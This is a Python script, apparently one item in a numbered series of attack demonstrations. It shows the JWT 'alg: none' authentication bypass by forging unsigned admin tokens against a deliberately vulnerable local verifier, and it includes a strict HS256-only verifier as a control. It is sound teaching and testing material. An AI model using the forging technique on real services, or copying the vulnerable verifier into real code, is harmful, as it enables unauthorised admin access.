#!/usr/bin/env python3
"""
C229: JWT `alg: none` Signature-Stripping Authentication Bypass
=============================================================
Demonstrates the classic JWT `alg: none` vulnerability where a server trusts
the untrusted `alg` header field and skips HMAC verification when `alg == "none"`:
- Attack: `20/20` forged `role=admin` tokens with empty signatures accepted by
  the vulnerable verifier.
- Control: `0/20` accepted by a strict allowlist verifier requiring `HS256`.

Primitive : jwt alg none bypass
Technique : C229: JWT `alg: none` Signature-Stripping Authentication Bypass
Target    : kind=attack, scale=unspecified (local self-contained harness)
Verifier  : main() assertions in c229_jwt_alg_none_bypass.py
Control   : see negative-control assertion in main()
"""

KIND = "attack"
import base64
import hashlib
import hmac
import json
import os


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_dec(s: str) -> bytes:
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def verify_jwt_buggy(token: str, secret: bytes) -> dict | None:
    hdr_b64, pay_b64, sig_b64 = token.split(".")
    hdr = json.loads(b64u_dec(hdr_b64))
    if hdr.get("alg") == "none":
        return json.loads(b64u_dec(pay_b64))
    expected = b64u(hmac.new(secret, f"{hdr_b64}.{pay_b64}".encode(), hashlib.sha256).digest())
    if hmac.compare_digest(sig_b64, expected):
        return json.loads(b64u_dec(pay_b64))
    return None


def verify_jwt_strict(token: str, secret: bytes) -> dict | None:
    hdr_b64, pay_b64, sig_b64 = token.split(".")
    hdr = json.loads(b64u_dec(hdr_b64))
    if hdr.get("alg") != "HS256":
        return None
    expected = b64u(hmac.new(secret, f"{hdr_b64}.{pay_b64}".encode(), hashlib.sha256).digest())
    if hmac.compare_digest(sig_b64, expected):
        return json.loads(b64u_dec(pay_b64))
    return None


def main():
    trials = 20
    bypassed = 0
    strict_ctrl = 0

    for i in range(trials):
        secret = os.urandom(32)
        forged_hdr = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode())
        forged_pay = b64u(json.dumps({"sub": f"user-{i}", "role": "admin"}).encode())
        forged_tok = f"{forged_hdr}.{forged_pay}."

        claims = verify_jwt_buggy(forged_tok, secret)
        if claims is not None and claims.get("role") == "admin":
            bypassed += 1

        if verify_jwt_strict(forged_tok, secret) is not None:
            strict_ctrl += 1

    print(f"c229_jwt_alg_none_bypass: bypassed={bypassed}/{trials}, strict_allowlist_ctrl={strict_ctrl}/{trials}")
    assert bypassed == trials
    assert strict_ctrl == 0
    return {"bypassed": bypassed, "strict_ctrl": strict_ctrl}


if __name__ == "__main__":
    main()
